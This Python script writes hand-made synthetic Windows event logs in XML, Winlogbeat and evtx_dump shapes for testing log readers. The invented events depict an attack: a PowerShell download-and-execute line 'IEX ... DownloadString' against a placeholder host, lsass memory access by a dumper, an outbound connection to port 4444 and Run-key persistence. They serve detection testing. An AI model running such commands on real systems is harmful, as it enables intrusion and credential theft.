"""Write examples/logs/: synthetic Windows events (SYNTHETIC, written by hand for tests and the offline demo).

Every value is invented (host WS01, user alice, example paths). The same
events are written in three shapes so the readers can be compared:

* ``synthetic-windows.xml``: one ``<Event>`` per line (like Splunk XmlWinEventLog);
* ``synthetic-winlogbeat.ndjson``: Winlogbeat documents;
* ``synthetic-evtx-dump.ndjson``: ``evtx_dump -o jsonl`` shape.

    uv run python scripts/make_synthetic_windows_logs.py
"""

from __future__ import annotations

import json
from pathlib import Path
from xml.sax.saxutils import escape, quoteattr

OUT = Path(__file__).resolve().parent.parent / "examples" / "logs"
SYSMON = ("Microsoft-Windows-Sysmon", "{5770385f-c22a-43e0-bf4c-06f5698ffbd9}", "Microsoft-Windows-Sysmon/Operational")
SECURITY = ("Microsoft-Windows-Security-Auditing", "{54849625-5478-4994-a5ba-3e3b0328c30d}", "Security")
SCM = ("Service Control Manager", "{555908d1-a6d7-4695-8e1e-26931d2012f4}", "System")
PWSH = ("Microsoft-Windows-PowerShell", "{a0c1853b-5c40-4b15-8766-3cf1c58f985a}", "Microsoft-Windows-PowerShell/Operational")
P_GUID = "{11111111-2222-3333-4444-000000000001}"
C_GUID = "{11111111-2222-3333-4444-000000000002}"

EVENTS: list[tuple[tuple[str, str, str], int, dict[str, str]]] = [
    (SYSMON, 1, {"RuleName": "-", "UtcTime": "2026-01-05 10:00:01.000", "ProcessGuid": C_GUID, "ProcessId": "4242",
                 "Image": "C:\\Windows\\System32\\cmd.exe", "FileVersion": "10.0", "Description": "Windows Command Processor",
                 "Product": "Microsoft Windows", "Company": "Microsoft Corporation", "OriginalFileName": "Cmd.Exe",
                 "CommandLine": "cmd.exe /c whoami /all", "CurrentDirectory": "C:\\Users\\alice\\", "User": "WS01\\alice",
                 "LogonGuid": "{11111111-2222-3333-4444-0000000000aa}", "LogonId": "0x3e7", "TerminalSessionId": "1",
                 "IntegrityLevel": "High", "Hashes": "SHA256=0000000000000000000000000000000000000000000000000000000000000001",
                 "ParentProcessGuid": P_GUID, "ParentProcessId": "4000", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                 "ParentCommandLine": "powershell.exe", "ParentUser": "WS01\\alice"}),
    (SYSMON, 3, {"RuleName": "-", "UtcTime": "2026-01-05 10:00:02.000", "ProcessGuid": C_GUID, "ProcessId": "4242",
                 "Image": "C:\\Users\\Public\\tool.exe", "User": "WS01\\alice", "Protocol": "tcp", "Initiated": "true",
                 "SourceIsIpv6": "false", "SourceIp": "192.0.2.10", "SourceHostname": "WS01", "SourcePort": "50000",
                 "SourcePortName": "-", "DestinationIsIpv6": "false", "DestinationIp": "198.51.100.7", "DestinationHostname": "-",
                 "DestinationPort": "4444", "DestinationPortName": "-"}),
    (SYSMON, 4, {"UtcTime": "2026-01-05 10:00:00.000", "State": "Started", "Version": "15.15", "SchemaVersion": "4.90"}),
    (SYSMON, 5, {"RuleName": "-", "UtcTime": "2026-01-05 10:00:09.000", "ProcessGuid": C_GUID, "ProcessId": "4242",
                 "Image": "C:\\Windows\\System32\\cmd.exe", "User": "WS01\\alice"}),
    (SYSMON, 7, {"RuleName": "-", "UtcTime": "2026-01-05 10:00:03.000", "ProcessGuid": P_GUID, "ProcessId": "4000",
                 "Image": "C:\\Windows\\System32\\rundll32.exe", "ImageLoaded": "C:\\Users\\Public\\evil.dll", "FileVersion": "-",
                 "Description": "-", "Product": "-", "Company": "-", "OriginalFileName": "-", "Hashes": "SHA256=0000000000000000000000000000000000000000000000000000000000000002",
                 "Signed": "false", "Signature": "-", "SignatureStatus": "Unavailable", "User": "WS01\\alice"}),
    (SYSMON, 8, {"RuleName": "-", "UtcTime": "2026-01-05 10:00:04.000", "SourceProcessGuid": P_GUID, "SourceProcessId": "4000",
                 "SourceImage": "C:\\Users\\Public\\tool.exe", "TargetProcessGuid": C_GUID, "TargetProcessId": "700",
                 "TargetImage": "C:\\Windows\\System32\\lsass.exe", "NewThreadId": "1234", "StartAddress": "0x00007FF600001000",
                 "StartModule": "", "StartFunction": "", "SourceUser": "WS01\\alice", "TargetUser": "NT AUTHORITY\\SYSTEM"}),
    (SYSMON, 10, {"RuleName": "-", "UtcTime": "2026-01-05 10:00:05.000", "SourceProcessGUID": P_GUID, "SourceProcessId": "4000",
                  "SourceThreadId": "4001", "SourceImage": "C:\\Users\\Public\\dumper.exe", "TargetProcessGUID": C_GUID,
                  "TargetProcessId": "700", "TargetImage": "C:\\Windows\\system32\\lsass.exe", "GrantedAccess": "0x1410",
                  "CallTrace": "C:\\Windows\\SYSTEM32\\ntdll.dll+9d4c4|C:\\Windows\\System32\\dbghelp.dll+1a2b|UNKNOWN(00007FF600001000)",
                  "SourceUser": "WS01\\alice", "TargetUser": "NT AUTHORITY\\SYSTEM"}),
    (SYSMON, 11, {"RuleName": "-", "UtcTime": "2026-01-05 10:00:06.000", "ProcessGuid": C_GUID, "ProcessId": "4242",
                  "Image": "C:\\Windows\\System32\\cmd.exe", "TargetFilename": "C:\\Users\\Public\\payload.ps1",
                  "CreationUtcTime": "2026-01-05 10:00:06.000", "User": "WS01\\alice"}),
    (SYSMON, 12, {"RuleName": "-", "EventType": "CreateKey", "UtcTime": "2026-01-05 10:00:07.000", "ProcessGuid": C_GUID,
                  "ProcessId": "4242", "Image": "C:\\Windows\\System32\\reg.exe",
                  "TargetObject": "HKU\\S-1-5-21-0-0-0-1001\\Software\\Example\\Run", "User": "WS01\\alice"}),
    (SYSMON, 13, {"RuleName": "-", "EventType": "SetValue", "UtcTime": "2026-01-05 10:00:08.000", "ProcessGuid": C_GUID,
                  "ProcessId": "4242", "Image": "C:\\Windows\\System32\\reg.exe",
                  "TargetObject": "HKU\\S-1-5-21-0-0-0-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
                  "Details": "C:\\Users\\Public\\tool.exe", "User": "WS01\\alice"}),
    (SYSMON, 22, {"RuleName": "-", "UtcTime": "2026-01-05 10:00:09.500", "ProcessGuid": C_GUID, "ProcessId": "4242",
                  "QueryName": "example.invalid", "QueryStatus": "9003", "QueryResults": "-", "Image": "C:\\Users\\Public\\tool.exe",
                  "User": "WS01\\alice"}),
    (SECURITY, 4624, {"SubjectUserSid": "S-1-5-18", "SubjectUserName": "WS01$", "SubjectDomainName": "EXAMPLE", "SubjectLogonId": "0x3e7",
                      "TargetUserSid": "S-1-5-21-0-0-0-1001", "TargetUserName": "alice", "TargetDomainName": "EXAMPLE",
                      "TargetLogonId": "0x1a2b3c", "LogonType": "3", "LogonProcessName": "NtLmSsp ", "AuthenticationPackageName": "NTLM",
                      "WorkstationName": "WS02", "LogonGuid": "{00000000-0000-0000-0000-000000000000}", "TransmittedServices": "-",
                      "LmPackageName": "NTLM V2", "KeyLength": "128", "ProcessId": "0x0", "ProcessName": "-", "IpAddress": "192.0.2.20",
                      "IpPort": "49152", "ImpersonationLevel": "%%1833", "RestrictedAdminMode": "-", "TargetOutboundUserName": "-",
                      "TargetOutboundDomainName": "-", "VirtualAccount": "%%1843", "TargetLinkedLogonId": "0x0", "ElevatedToken": "%%1843"}),
    (SECURITY, 4625, {"SubjectUserSid": "S-1-0-0", "SubjectUserName": "-", "SubjectDomainName": "-", "SubjectLogonId": "0x0",
                      "TargetUserSid": "S-1-0-0", "TargetUserName": "administrator", "TargetDomainName": "EXAMPLE",
                      "Status": "0xc000006d", "FailureReason": "%%2313", "SubStatus": "0xc000006a", "LogonType": "3",
                      "LogonProcessName": "NtLmSsp ", "AuthenticationPackageName": "NTLM", "WorkstationName": "ATTACKER",
                      "TransmittedServices": "-", "LmPackageName": "-", "KeyLength": "0", "ProcessId": "0x0", "ProcessName": "-",
                      "IpAddress": "192.0.2.66", "IpPort": "0"}),
    (SECURITY, 4672, {"SubjectUserSid": "S-1-5-21-0-0-0-500", "SubjectUserName": "administrator", "SubjectDomainName": "EXAMPLE",
                      "SubjectLogonId": "0x1a2b3d", "PrivilegeList": "SeDebugPrivilege\n\t\t\tSeBackupPrivilege"}),
    (SECURITY, 4688, {"SubjectUserSid": "S-1-5-21-0-0-0-1001", "SubjectUserName": "alice", "SubjectDomainName": "EXAMPLE",
                      "SubjectLogonId": "0x1a2b3c", "NewProcessId": "0x10a2", "NewProcessName": "C:\\Windows\\System32\\whoami.exe",
                      "TokenElevationType": "%%1937", "ProcessId": "0x1092", "CommandLine": "whoami /priv", "TargetUserSid": "S-1-0-0",
                      "TargetUserName": "-", "TargetDomainName": "-", "TargetLogonId": "0x0",
                      "ParentProcessName": "C:\\Windows\\System32\\cmd.exe", "MandatoryLabel": "S-1-16-12288"}),
    (SECURITY, 4769, {"TargetUserName": "alice@EXAMPLE.TEST", "TargetDomainName": "EXAMPLE.TEST", "ServiceName": "svc_sql",
                      "ServiceSid": "S-1-5-21-0-0-0-2001", "TicketOptions": "0x40810000", "TicketEncryptionType": "0x17",
                      "IpAddress": "::ffff:192.0.2.10", "IpPort": "50001", "Status": "0x0",
                      "LogonGuid": "{11111111-2222-3333-4444-0000000000bb}", "TransmittedServices": "-"}),
    (SCM, 7045, {"ServiceName": "ExampleSvc", "ImagePath": "%COMSPEC% /c echo example > \\\\.\\pipe\\example", "ServiceType": "user mode service",
                 "StartType": "demand start", "AccountName": "LocalSystem"}),
    (PWSH, 4104, {"MessageNumber": "1", "MessageTotal": "1", "ScriptBlockText": "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1')",
                  "ScriptBlockId": "{11111111-2222-3333-4444-0000000000cc}", "Path": ""}),
]


def system(prov: tuple[str, str, str], eid: int, n: int) -> dict[str, str]:
    return {"ProviderName": prov[0], "ProviderGuid": prov[1], "EventID": str(eid), "Version": "5", "Level": "4", "Task": "1",
            "Opcode": "0", "Keywords": "0x8000000000000000", "TimeCreated": f"2026-01-05T10:00:{n:02d}.1234567Z",
            "EventRecordID": str(1000 + n), "ProcessID": "3000", "ThreadID": "3100", "Channel": prov[2], "Computer": "WS01.example.test",
            "UserID": "S-1-5-18"}


def to_xml(prov, eid: int, data: dict[str, str], n: int) -> str:
    s = system(prov, eid, n)
    parts = [
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>",
        f"<Provider Name={quoteattr(s['ProviderName'])} Guid={quoteattr(s['ProviderGuid'])}/>",
        f"<EventID>{eid}</EventID><Version>{s['Version']}</Version><Level>{s['Level']}</Level><Task>{s['Task']}</Task>",
        f"<Opcode>{s['Opcode']}</Opcode><Keywords>{s['Keywords']}</Keywords><TimeCreated SystemTime='{s['TimeCreated']}'/>",
        f"<EventRecordID>{s['EventRecordID']}</EventRecordID><Correlation/><Execution ProcessID='{s['ProcessID']}' ThreadID='{s['ThreadID']}'/>",
        f"<Channel>{escape(s['Channel'])}</Channel><Computer>{s['Computer']}</Computer><Security UserID='{s['UserID']}'/></System><EventData>",
    ]
    parts += [f"<Data Name={quoteattr(k)}>{escape(v)}</Data>" for k, v in data.items()]
    parts.append("</EventData></Event>")
    return "".join(parts)


def to_winlogbeat(prov, eid: int, data: dict[str, str], n: int) -> dict:
    s = system(prov, eid, n)
    return {"@timestamp": s["TimeCreated"], "event": {"code": str(eid), "provider": prov[0]}, "log": {"level": "information"},
            "host": {"name": "WS01"},
            "winlog": {"event_id": str(eid), "provider_name": prov[0], "provider_guid": prov[1], "channel": prov[2],
                       "computer_name": s["Computer"], "record_id": int(s["EventRecordID"]), "version": 5, "opcode": "Info", "task": "",
                       "process": {"pid": 3000, "thread": {"id": 3100}}, "user": {"identifier": "S-1-5-18"},
                       "keywords": ["Audit Success"], "event_data": data}}


def to_evtx_dump(prov, eid: int, data: dict[str, str], n: int) -> dict:
    s = system(prov, eid, n)
    typed = {k: (int(v) if v.isdigit() and k.endswith(("Id", "ID", "Port")) else v) for k, v in data.items()}
    return {"Event": {"#attributes": {"xmlns": "http://schemas.microsoft.com/win/2004/08/events/event"}, "System": {
        "Provider": {"#attributes": {"Name": prov[0], "Guid": prov[1]}}, "EventID": eid, "Version": 5, "Level": 4, "Task": 1, "Opcode": 0,
        "Keywords": s["Keywords"], "TimeCreated": {"#attributes": {"SystemTime": s["TimeCreated"]}}, "EventRecordID": int(s["EventRecordID"]),
        "Correlation": None, "Execution": {"#attributes": {"ProcessID": 3000, "ThreadID": 3100}}, "Channel": prov[2],
        "Computer": s["Computer"], "Security": {"#attributes": {"UserID": "S-1-5-18"}}}, "EventData": typed}}


def main() -> None:
    OUT.mkdir(parents=True, exist_ok=True)
    head = "SYNTHETIC test data written by scripts/make_synthetic_windows_logs.py; every value is invented."
    xml_lines = [to_xml(p, e, d, i) for i, (p, e, d) in enumerate(EVENTS, start=1)]
    (OUT / "synthetic-windows.xml").write_text("<!-- " + head + " -->\n" + "\n".join(xml_lines) + "\n", encoding="utf-8")
    with open(OUT / "synthetic-winlogbeat.ndjson", "w", encoding="utf-8") as fh:
        for i, (p, e, d) in enumerate(EVENTS, start=1):
            fh.write(json.dumps(to_winlogbeat(p, e, d, i), sort_keys=True) + "\n")
    with open(OUT / "synthetic-evtx-dump.ndjson", "w", encoding="utf-8") as fh:
        for i, (p, e, d) in enumerate(EVENTS, start=1):
            fh.write(json.dumps(to_evtx_dump(p, e, d, i), sort_keys=True) + "\n")
    print(f"{len(EVENTS)} events x 3 shapes -> {OUT}")


if __name__ == "__main__":
    main()
